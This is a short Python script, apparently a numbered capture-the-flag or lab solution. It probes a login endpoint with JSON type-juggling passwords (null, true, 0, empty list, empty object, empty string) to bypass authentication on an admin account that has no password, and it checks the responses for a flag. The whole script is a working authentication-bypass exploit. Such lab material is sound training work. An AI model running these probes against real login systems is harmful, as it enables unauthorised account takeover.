"""24 Authentication bypass: JSON lets us send null; the admin account has no password (None)."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/auth/login"


def login(body):
    r = requests.post(URL, json=body)
    return r.status_code, r.text.strip()


step("Baseline")
show("alice correct", login({"username": "alice", "password": "alice-pass-123"}))
show("admin guess", login({"username": "admin", "password": "admin"}))
flag = None
step("Type juggling probes: JSON can carry types a form cannot")
for pw in [None, True, 0, [], {}, ""]:
    code, body = login({"username": "admin", "password": pw})
    print(f"    password={pw!r:6} -> {code} {body[:80]}")
    if find_flag(body):
        flag = find_flag(body)
done(flag)
